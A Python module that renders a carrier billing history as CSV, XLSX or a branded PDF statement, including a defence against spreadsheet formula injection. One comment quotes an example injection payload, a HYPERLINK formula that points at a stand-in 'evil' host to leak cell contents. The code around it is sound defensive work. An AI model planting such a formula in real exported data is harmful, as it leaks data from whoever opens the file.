"""Tabular exports for the carrier-owner billing history (CSV / XLSX / PDF).

Backs the download buttons on Settings → Balance: the owner picks a period, and
the top-up history or ledger for that period is rendered as a spreadsheet or a
branded PDF statement.  Exports cover the **whole filtered range**, not just the
page the table happens to be showing.

One column spec drives all three renderers, so a column added here shows up in
every format.  Money stays integer cents until the moment it is rendered: a
spreadsheet gets a real number (formatted as currency by the sheet), CSV gets a
plain decimal that re-imports cleanly, and the PDF gets ``$1,234.56``.
"""

from __future__ import annotations

import asyncio
import csv
import io
from dataclasses import dataclass
from datetime import UTC, datetime
from typing import Any, Literal

import structlog
from fleetmule_core.services.billing.receipt_service import (
    BRAND_COLOR,
    COMPANY_ADDRESS_LINES,
    COMPANY_EMAIL,
    COMPANY_NAME,
)
from fleetmule_core.services.docs.pdf.brand import wordmark_png_data_uri

logger = structlog.get_logger()

ExportFormat = Literal["csv", "xlsx", "pdf"]

MEDIA_TYPES: dict[str, str] = {
    "csv": "text/csv",
    "xlsx": "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
    "pdf": "application/pdf",
}

# A statement PDF is a paginated document, not a data dump — past this many rows
# the export is truncated (with a note on the page) and the user is pointed at
# the spreadsheet formats, whose ceiling is an order of magnitude higher (see
# ``_EXPORT_MAX_ROWS`` in the billing endpoints).  A spreadsheet is never
# silently shortened: a period over that ceiling is refused outright.
PDF_MAX_ROWS = 5000

# Wordmark size in the statement header (px), preserving the 1036:157 aspect.
_LOGO_HEIGHT = 22
_LOGO_WIDTH = round(_LOGO_HEIGHT * 1036 / 157)


@dataclass(frozen=True)
class ExportColumn:
    """One column of an export table.

    ``kind`` decides how the raw row value is rendered per format:

    * ``text``     — ``str(value)`` ("" for None), formula-neutralized for
      the spreadsheet formats
    * ``money``    — integer **cents**
    * ``datetime`` — an aware/naive ``datetime`` (rendered in UTC)

    ``width`` is a **relative weight** for the PDF statement's column layout
    (see ``_column_widths``); it is meaningless to CSV and XLSX, which size
    themselves.  Leave it unset to take the default for the ``kind``, and raise
    it on the column carrying the longest free text.
    """

    key: str
    header: str
    kind: Literal["text", "money", "datetime"] = "text"
    width: float | None = None


def _as_utc(value: datetime) -> datetime:
    return value.replace(tzinfo=UTC) if value.tzinfo is None else value.astimezone(UTC)


def _money_str(cents: Any, *, symbol: bool) -> str:
    amount = int(cents or 0) / 100
    return f"${amount:,.2f}" if symbol else f"{amount:.2f}"


# Excel and Sheets read a leading =, +, -, @, tab or CR as the start of a
# formula, and openpyxl goes further: it binds any multi-character string
# starting with "=" as a real formula cell rather than text.  Text columns carry
# user-supplied data (a ledger description embeds a driver/candidate name, a
# carrier name is free text), so an unescaped cell like
# ``=HYPERLINK("https://evil/"&A2,"Open")`` would execute on the owner's machine
# when they open the download — and CSV ships a BOM precisely so Excel opens it.
# A leading apostrophe is the standard defusal: Excel strips it on display and
# keeps the value inert.
_FORMULA_LEADERS = frozenset("=+-@\t\r")


def _neutralize(text: str) -> str:
    """Defuse a cell a spreadsheet would otherwise interpret as a formula."""
    return f"'{text}" if text[:1] in _FORMULA_LEADERS else text


def _cell(column: ExportColumn, value: Any, *, fmt: ExportFormat) -> Any:
    """Render one value for one format (XLSX keeps native numbers/datetimes)."""
    if value is None:
        return None if fmt == "xlsx" else ""
    if column.kind == "money":
        if fmt == "xlsx":
            return int(value) / 100
        return _money_str(value, symbol=fmt == "pdf")
    if column.kind == "datetime":
        moment = _as_utc(value)
        if fmt == "xlsx":
            # Excel has no timezone concept — store the UTC wall clock.
            return moment.replace(tzinfo=None)
        if fmt == "pdf":
            return moment.strftime("%b %d, %Y %H:%M")
        return moment.strftime("%Y-%m-%d %H:%M:%S")
    text = str(value)
    # Money/datetime cells are machine-generated and must stay re-importable;
    # only free text needs defusing, and only where a spreadsheet reads it.
    return _neutralize(text) if fmt in ("csv", "xlsx") else text


def build_csv(columns: list[ExportColumn], rows: list[dict[str, Any]]) -> bytes:
    """Render the table as RFC 4180 CSV (UTF-8 with a BOM, so Excel opens it)."""
    buffer = io.StringIO()
    writer = csv.writer(buffer)
    writer.writerow([column.header for column in columns])
    for row in rows:
        writer.writerow(
            [_cell(column, row.get(column.key), fmt="csv") for column in columns]
        )
    return buffer.getvalue().encode("utf-8-sig")


def build_xlsx(
    columns: list[ExportColumn],
    rows: list[dict[str, Any]],
    *,
    sheet_name: str = "Export",
) -> bytes:
    """Render the table as a single-sheet workbook with typed, formatted cells."""
    from openpyxl import Workbook  # noqa: PLC0415 — heavy import, export-only
    from openpyxl.styles import Font
    from openpyxl.utils import get_column_letter

    workbook = Workbook()
    sheet = workbook.active
    # Excel rejects sheet names over 31 chars or containing []:*?/\
    sheet.title = sheet_name[:31]

    sheet.append([column.header for column in columns])
    for cell in sheet[1]:
        cell.font = Font(bold=True)

    for row in rows:
        sheet.append(
            [_cell(column, row.get(column.key), fmt="xlsx") for column in columns]
        )

    for index, column in enumerate(columns, start=1):
        letter = get_column_letter(index)
        if column.kind == "money":
            number_format = '"$"#,##0.00'
        elif column.kind == "datetime":
            number_format = "yyyy-mm-dd hh:mm"
        else:
            number_format = None
        if number_format:
            for cell in sheet[letter][1:]:
                cell.number_format = number_format
        width = max(
            len(column.header),
            *(
                len(str(_cell(column, row.get(column.key), fmt="csv")))
                for row in (rows or [{}])
            ),
        )
        sheet.column_dimensions[letter].width = min(max(width + 3, 12), 48)

    sheet.freeze_panes = "A2"

    buffer = io.BytesIO()
    workbook.save(buffer)
    return buffer.getvalue()


def _escape(value: Any) -> str:
    return (
        str(value if value is not None else "")
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
    )


_STATEMENT_STYLE = """
  @page { margin: 40px 40px; }
  body {
    font-family: Helvetica, Arial, sans-serif; color: #1a1a1a;
    font-size: 10px; line-height: 1.4;
  }
  h1 { font-size: 22px; margin: 0; }
  .muted { color: #6b7280; }
  table { width: 100%; border-collapse: collapse; }
  .header td { vertical-align: middle; }
  .logo-cell { text-align: right; }
  .parties { margin-top: 20px; }
  .parties td { vertical-align: top; width: 50%; padding-right: 16px; }
  .parties .heading { font-weight: bold; }
  .meta { margin-top: 16px; }
  .meta td { padding: 1px 0; }
  .meta .label { color: #111; font-weight: bold; width: 130px; }
  .items { margin-top: 22px; }
  .items th {
    text-align: left; color: __BRAND__; font-weight: bold;
    border-bottom: 1px solid #e5e7eb; padding: 0 6px 6px 0; font-size: 9px;
  }
  .items td {
    padding: 6px 6px 6px 0; vertical-align: top;
    border-bottom: 1px solid #f3f4f6;
  }
  .num { text-align: right; padding-right: 0; }
  .empty { padding: 18px 0; color: #6b7280; }
  .footer { color: #9ca3af; font-size: 8px; margin-top: 26px; }
""".replace("__BRAND__", BRAND_COLOR)


def _logo_html() -> str:
    logo = wordmark_png_data_uri(_LOGO_HEIGHT, fill=BRAND_COLOR)
    if logo:
        return (
            f"<img src='{logo}' width='{_LOGO_WIDTH}' height='{_LOGO_HEIGHT}' "
            f"alt='{COMPANY_NAME}' />"
        )
    return f"<div class='wordmark'>{COMPANY_NAME}</div>"


# Relative column weights for a column that does not declare its own.  A date
# and a free-text cell get the same share; money renders short and fixed-length,
# so it gets less.
_DEFAULT_WIDTHS: dict[str, float] = {"text": 2.0, "money": 1.4, "datetime": 2.0}


def _column_widths(columns: list[ExportColumn]) -> list[str]:
    """Percentage width per column, for the statement table's cells.

    xhtml2pdf has no automatic table layout: a column is sized from whatever
    explicit width its cells carry, and a cell with no child nodes at all — an
    empty string, which is exactly what a top-up row's blank Carrier renders as
    — pins its column to the width of its own padding (``tables.py``: "If there
    are no child nodes, nothing within the column can change the width").  Later
    rows only ever widen a column that was never sized, so one blank cell
    collapses the column to ~4pt for the whole table and its text is drawn on
    top of the next column (ENG-765).

    Emitting a width on **every** cell takes the decision away from that code
    path: xhtml2pdf reads the explicit width first and never consults the
    child-node fallback.  Both the header and the body cells need it — a body
    cell is processed after the header and would otherwise overwrite it.
    """
    if not columns:
        return []
    weights = [
        column.width if column.width is not None else _DEFAULT_WIDTHS[column.kind]
        for column in columns
    ]
    # `or 1.0` only guards a spec that weighted every column at 0 — a division
    # error is a worse answer than an evenly split table.
    total = sum(weights) or 1.0
    widths = [round(weight / total * 100, 4) for weight in weights]
    # Absorb the rounding drift in the last column so the row always sums to
    # 100% and reportlab has no remainder to distribute on its own.
    widths[-1] = round(100 - sum(widths[:-1]), 4)
    return [f"{width}%" for width in widths]


def render_statement_html(
    columns: list[ExportColumn],
    rows: list[dict[str, Any]],
    *,
    title: str,
    account_lines: list[str],
    meta: list[tuple[str, str]],
    truncated: bool = False,
) -> str:
    """Build the statement HTML fed to xhtml2pdf."""

    def _align(column: ExportColumn) -> str:
        return "num" if column.kind == "money" else ""

    widths = _column_widths(columns)
    head_html = "".join(
        f"<th class='{_align(column)}' width='{width}'>{_escape(column.header)}</th>"
        for column, width in zip(columns, widths, strict=True)
    )
    if rows:
        body_html = "".join(
            "<tr>"
            + "".join(
                f"<td class='{_align(column)}' width='{width}'>"
                f"{_escape(_cell(column, row.get(column.key), fmt='pdf'))}</td>"
                for column, width in zip(columns, widths, strict=True)
            )
            + "</tr>"
            for row in rows
        )
    else:
        body_html = (
            f"<tr><td class='empty' colspan='{len(columns)}'>"
            "No activity in this period.</td></tr>"
        )

    meta_rows = "".join(
        f"<tr><td class='label'>{_escape(label)}</td><td>{_escape(value)}</td></tr>"
        for label, value in meta
    )
    # xhtml2pdf warns on an empty <table>, so drop the block entirely when there
    # is no metadata to show.
    meta_html = f"<table class='meta'>{meta_rows}</table>" if meta_rows else ""
    company_html = "<br/>".join(
        [f"<strong>{COMPANY_NAME}</strong>", *COMPANY_ADDRESS_LINES]
        + [f"<span class='muted'>{COMPANY_EMAIL}</span>"]
    )
    account_html = "<br/>".join(_escape(line) for line in account_lines if line)
    truncated_html = (
        f"<div class='footer'>Truncated to the first {PDF_MAX_ROWS:,} rows — "
        "export as CSV or XLSX for the complete period.</div>"
        if truncated
        else ""
    )

    return f"""<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8" />
<style>{_STATEMENT_STYLE}</style>
</head>
<body>
  <table class="header">
    <tr>
      <td><h1>{_escape(title)}</h1></td>
      <td class="logo-cell">{_logo_html()}</td>
    </tr>
  </table>

  <table class="parties">
    <tr>
      <td>
        <div class="heading">From</div>
        {company_html}
      </td>
      <td>
        <div class="heading">Account</div>
        {account_html}
      </td>
    </tr>
  </table>

  {meta_html}

  <table class="items">
    <thead><tr>{head_html}</tr></thead>
    <tbody>{body_html}</tbody>
  </table>

  {truncated_html}
  <div class="footer">
    Generated {datetime.now(UTC).strftime("%b %d, %Y %H:%M")} UTC by {COMPANY_NAME}.
  </div>
</body>
</html>"""


def _statement_pdf_bytes(html: str) -> bytes:
    """Lay the statement out with xhtml2pdf. Blocking — call off the event loop.

    The markup is ours (``render_statement_html`` escapes every value it
    interpolates), so it goes straight to pisa the way a receipt does, rather
    than through the sandboxed uploaded-document renderer — that one sanitizes
    away the statement's own stylesheet and inline wordmark.
    """
    from xhtml2pdf import pisa  # noqa: PLC0415 — heavy import, export-only

    buffer = io.BytesIO()
    result = pisa.CreatePDF(src=html, dest=buffer)
    payload = buffer.getvalue()
    if result.err or not payload.startswith(b"%PDF"):
        raise RuntimeError("Failed to render the statement PDF")
    return payload


async def build_pdf(
    columns: list[ExportColumn],
    rows: list[dict[str, Any]],
    *,
    title: str,
    account_lines: list[str],
    meta: list[tuple[str, str]],
    truncated: bool = False,
) -> bytes:
    """Render the table as a branded PDF statement."""
    html = render_statement_html(
        columns,
        rows,
        title=title,
        account_lines=account_lines,
        meta=meta,
        truncated=truncated,
    )
    # Laying out up to PDF_MAX_ROWS is CPU-bound and blocking; keep it off the
    # event loop so one big statement does not stall the worker.
    return await asyncio.to_thread(_statement_pdf_bytes, html)


def period_label(start: datetime | None, end: datetime | None) -> str:
    """Human-readable description of the exported period (for the PDF + filename)."""
    fmt = "%b %d, %Y"
    if start and end:
        return f"{_as_utc(start).strftime(fmt)} – {_as_utc(end).strftime(fmt)}"
    if start:
        return f"Since {_as_utc(start).strftime(fmt)}"
    if end:
        return f"Through {_as_utc(end).strftime(fmt)}"
    return "All time"
